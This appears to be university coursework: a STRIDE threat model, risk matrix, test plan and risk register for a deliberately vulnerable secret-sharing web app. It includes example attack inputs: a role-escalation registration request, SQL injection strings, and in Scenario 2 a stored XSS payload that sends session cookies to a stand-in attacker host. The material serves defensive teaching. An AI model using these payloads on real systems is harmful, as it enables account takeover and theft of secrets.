# 2. Threat Model — CloudVault Secret & File Sharing Platform

**Module:** CMP-X306 Secure Software Development (Level 6)  
**Assessment:** Resit Coursework — Group Artefact 2 (35 marks)  
**Methodology:** Microsoft STRIDE [1] + Qualitative Likelihood/Impact Risk Matrix  

---

## 2.1 System Decomposition & Trust Boundaries

CloudVault stores high-sensitivity assets (API keys, database connection strings, recovery phrases, and uploaded documents). Security boundaries separate untrusted user browsers from authenticated application logic and persistent storage:

```mermaid
flowchart LR
  User["Browser Client (Untrusted Zone)"] -->|TB1: HTTP :3000 / HTTPS :3443| API["Express API & Auth Middleware"]
  API -->|TB2: Node SQLite Queries| DB[("SQLite DB: users, secrets, audit_logs")]
  API -->|TB3: Local Disk I/O| Disk["File Storage: data/uploads/"]
```

- **TB1 (Network / Client-to-Server Boundary):** All HTTP/HTTPS requests, cookies (`cv_session`), Bearer JWTs, query parameters, and multipart file uploads cross TB1.
- **TB2 (Application-to-Database Boundary):** Route handlers construct SQL queries against `data/cloudvault.db`.
- **TB3 (Application-to-Filesystem Boundary):** Multer writes and Express serves uploaded files from `data/uploads/`.

---

## 2.2 Domain-Specific Attack Surface Analysis

For a multi-tenant cloud secret and file vault, the highest-value attack surface comprises:
1. **Identity & Registration Endpoints (`/api/auth/register`, `/api/auth/login`, `/api/auth/logout`):** Exposed pre-authentication; susceptible to privilege escalation via mass assignment, credential brute-forcing, and session token theft/replay.
2. **Object-Indexed Resource APIs (`/api/secrets/:id`, `/api/files/:id/download`, `/api/secrets/shared/:token`):** Sequential integer IDs (`1, 2, 3...`) and predictable share tokens expose cross-tenant data if object ownership is not enforced on every request.
3. **Search & Rich Input Sinks (`/api/secrets?q=`, secret title/content, file upload MIME handling):** User-supplied strings crossing into SQL queries or DOM `innerHTML` create Injection and Stored/Reflected XSS exposure.
4. **Administrative & Telemetry Endpoints (`/api/admin/audit-logs`, `/api/admin/users`, `/api/system/system-info`):** Expose operational metadata, user directories, and host paths if authentication or role-based access control (RBAC) is omitted.
5. **Transport & Browser Hardening Layer:** Plaintext HTTP availability, self-signed TLS certificates, and missing browser security headers (`CSP`, `HSTS`, `X-Frame-Options`).

---

## 2.3 STRIDE Threat Identification

| ID | STRIDE Category | Component / Endpoint | Threat Description |
| :--- | :--- | :--- | :--- |
| **T-01** | **Elevation of Privilege** | `POST /api/auth/register`, `GET /api/admin/users` | Unauthenticated user supplies `role: "admin"` during registration (mass assignment) or low-privileged user enumerates admin endpoints. |
| **T-02** | **Information Disclosure** | `GET /api/secrets/:id`, `GET /api/files/:id/download`, `GET /api/admin/audit-logs` | Cross-tenant Broken Object Level Authorisation (IDOR) allows `bob` to read `alice`'s secrets; unauthenticated callers access audit logs. |
| **T-03** | **Tampering / Info Disclosure** | `GET /api/secrets?q=` | SQL string interpolation permits injection payloads (`') OR 1=1 -- `) to bypass `owner_id` filtering and extract all users' secrets. |
| **T-04** | **Spoofing** | `POST /api/auth/login`, `cv_session` cookie, XSS sinks | Missing `HttpOnly`/`Secure` cookie flags allow XSS (`innerHTML`) to exfiltrate JWTs; absent rate limiting enables brute-force password guessing; weak default JWT secret risks token forgery. |
| **T-05** | **Information Disclosure / Repudiation** | HTTP `:3000`, `TLS`, `GET /api/system/system-info` | Unencrypted HTTP traffic exposes credentials on local/shared networks; debug telemetry leaks internal filesystem paths; missing token revocation allows logged-out JWT replay. |

---

## 2.4 Risk Matrix (5 Prioritised Threats)

Likelihood and Impact are scored on a 1–5 scale (`Risk Score = Likelihood × Impact`):
- **Critical (20–25)** | **High (12–19)** | **Medium (6–11)** | **Low (1–5)**

| Priority | Threat ID | Threat Summary | Likelihood (1–5) | Impact (1–5) | Score | Risk Level |
| :---: | :---: | :--- | :---: | :---: | :---: | :---: |
| **1** | **T-01** | Admin Privilege Escalation via Registration Mass Assignment | 5 | 5 | **25** | **Critical** |
| **2** | **T-02** | Cross-Tenant Secret & File Access (IDOR) + Unauthenticated Audit Logs | 5 | 4 | **20** | **Critical** |
| **3** | **T-03** | SQL Injection in Vault Search & Stored/DOM XSS in Secret Cards | 4 | 4 | **16** | **High** |
| **4** | **T-04** | Session Hijacking (Non-`HttpOnly` Cookie) & Brute-Force Login | 4 | 4 | **16** | **High** |
| **5** | **T-05** | Cleartext HTTP Exposure, Missing Security Headers & Internal Path Leak | 3 | 3 | **9** | **Medium** |

---

## 2.5 Detailed Attack Scenarios & Exploitability Assessment

### Scenario 1 — Unauthenticated Admin Escalation & Vault Exfiltration (T-01 + T-02)
- **Preconditions:** Network access to CloudVault `baseline` API (`http://localhost:3000`).
- **Attack Flow:**
  1. Attacker sends `POST /api/auth/register` with JSON `{"username":"attacker","email":"a@evil.local","password":"123","role":"admin"}`.
  2. Server honours client-supplied `role` (`src/routes/auth.js`), issuing a signed `admin` JWT.
  3. Attacker queries `GET /api/admin/users` and iterates `GET /api/secrets/1`, `/api/secrets/2`, ..., `/api/secrets/4` to exfiltrate `alice`'s production AWS key and `admin`'s KMS recovery phrase.
- **Exploitability:** **High (Trivial).** Requires no prior account, no special tooling beyond `curl`, and succeeds deterministically in two HTTP requests.

### Scenario 2 — Stored XSS to Session Cookie Theft (T-03 + T-04)
- **Preconditions:** Authenticated user or shared-secret viewer opens the Secrets Vault dashboard in `baseline` mode.
- **Attack Flow:**
  1. Attacker stores a secret or uses search input containing `<img src=x onerror=fetch('http://attacker/?c='+document.cookie)>`.
  2. `public/app.js` inserts `s.title` / `s.content` via `innerHTML` and no Content-Security-Policy (`CSP`) blocks inline event handlers.
  3. Because `cv_session` lacks `HttpOnly`, `document.cookie` exposes the JWT for session hijacking.
- **Exploitability:** **High.** Automated once rendered in a victim browser; mitigated in `hardened` mode by `textContent`, strict `CSP`, and `HttpOnly` cookies.

### Scenario 3 — SQL Injection via Search Filter (T-03)
- **Preconditions:** Any authenticated account (`bob`).
- **Attack Flow:** Attacker requests `GET /api/secrets?q=')%20OR%201=1%20--%20`. The interpolated SQL query bypasses `owner_id = 3` and returns all `4` secrets in `secrets`, regardless of owner.
- **Exploitability:** **High.** Single authenticated `GET` request exposes cross-tenant confidential records.

---

## 2.6 Business Context & Impact Analysis

In a production cloud secret-management context, CloudVault acts as a **tier-0 credential store**:
- **Confidentiality Impact (Severe):** Exposure of `Restricted` secrets (AWS keys, DB connection strings, KMS recovery phrases) leads directly to lateral movement into downstream cloud infrastructure, data breaches, and regulatory notification obligations (UK GDPR / ICO) [2].
- **Integrity & Accountability Impact (High):** Unauthenticated access to `/api/admin/audit-logs` and arbitrary privilege escalation undermine forensic non-repudiation and incident response trust.
- **Availability & Compliance Impact (Moderate):** Malicious file uploads (`.html`/`.svg` served inline) or deleted records via IDOR `DELETE /api/secrets/:id` disrupt team operations and violate least-privilege controls (OWASP ASVS / NIST SP 800-53).

---

## 2.7 Security Testing Plan

| Test ID | Target Area | Method / Probe | Expected Baseline Result | Expected Hardened Result |
| :--- | :--- | :--- | :--- | :--- |
| **TP-01** | Auth & Session | Inspect `Set-Cookie` flags; attempt 6+ invalid logins; replay JWT after `/logout` | Missing `HttpOnly`/`Secure`; no `429`; replayed JWT accepted | `HttpOnly; SameSite=Strict; Secure`; HTTP `429` after 5 fails; `401` on replay |
| **TP-02** | Unauthenticated API | `GET /api/admin/audit-logs` with no token/cookie | HTTP `200` returning logs | HTTP `401` (`403` for non-admin) |
| **TP-03** | Access Control (IDOR) | `bob` requests `GET /api/secrets/1` (owned by `alice`) | HTTP `200` with `alice`'s secret | HTTP `404` |
| **TP-04** | Input Validation (XSS/SQLi) | Search `') OR 1=1 -- `; submit `<img src=x onerror=alert(1)>` | SQLi returns 4 rows; `innerHTML` executes | SQLi returns 0 rows; `textContent` + CSP blocks execution |
| **TP-05** | HTTP Headers & TLS | `curl -I http://localhost:3000/`; `openssl s_client -connect localhost:3443` | Missing CSP/HSTS/XFO; `X-Powered-By` shown | Helmet headers enforced; `301` redirect to HTTPS; TLS 1.3 |

---

## 2.8 Risk Register

| Risk ID | Threat | Asset | STRIDE | Risk Level | Treatment | Residual Risk |
| :--- | :--- | :--- | :--- | :---: | :--- | :--- |
| **R-01** | Registration mass assignment (`role=admin`) | Admin Access | EoP | **Critical** | Force `role='user'` server-side; enforce `requireRole('admin')` | Low |
| **R-02** | Missing ownership check on secrets/files (IDOR) | Vault Secrets & Files | Info Disc / Tampering | **Critical** | Scope all SQL queries by `AND owner_id = ?` | Low |
| **R-03** | Unauthenticated `/api/admin/audit-logs` | Audit Trail | Info Disc | **High** | Add `requireAuth` + `requireRole('admin')` middleware | Low |
| **R-04** | SQL injection in `/api/secrets?q=` | Secrets Table | Tampering / Info Disc | **High** | Replace template string with parameterised `?` bindings | Low |
| **R-05** | Stored/DOM XSS & non-`HttpOnly` session cookie | User Sessions | Spoofing / EoP | **High** | Render with `textContent`, enable strict Helmet CSP & `HttpOnly; Secure; SameSite=Strict` | Low |
| **R-06** | Cleartext HTTP, missing headers, path leak & weak upload | Transport & Host | Info Disc | **Medium** | HTTP→HTTPS `301`, HSTS, extension/MIME allowlist, `nosniff`, generic errors | Low |

---

## References (IEEE)

[1] Microsoft, "The STRIDE Threat Model," Microsoft Learn, [Online]. Available: https://learn.microsoft.com/en-us/previous-versions/commerce-server/ee823878(v=cs.20)  
[2] Information Commissioner's Office (ICO), "Guide to the UK General Data Protection Regulation (UK GDPR) – Security," [Online]. Available: https://ico.org.uk/for-organisations/uk-gdpr-guidance-and-resources/security/
